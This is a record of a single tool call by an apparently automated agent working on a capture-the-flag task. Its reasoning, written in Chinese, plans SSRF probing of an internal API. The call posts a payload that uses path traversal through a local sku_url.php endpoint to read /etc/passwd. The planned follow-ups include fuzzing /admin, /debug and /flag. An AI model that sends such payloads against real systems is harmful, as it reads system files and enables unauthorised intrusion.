# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 对内部API进行路径遍历与特殊端点Fuzz探测flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag或异常信息泄露","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/../../../../etc/passwd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"对内部API进行路径遍历与特殊端点Fuzz探测flag","identifier":"ssrf_internal_api_path_fuzz","next_movements":[{"id":"vuln_exploit","op":"done"},{"content":"通过SSRF对内部API进行路径遍历(../../etc/passwd)、特殊端点(/admin,/debug,/flag)及HTTP方法篡改测试","id":"internal_api_path_traversal","op":"add"}]}
```

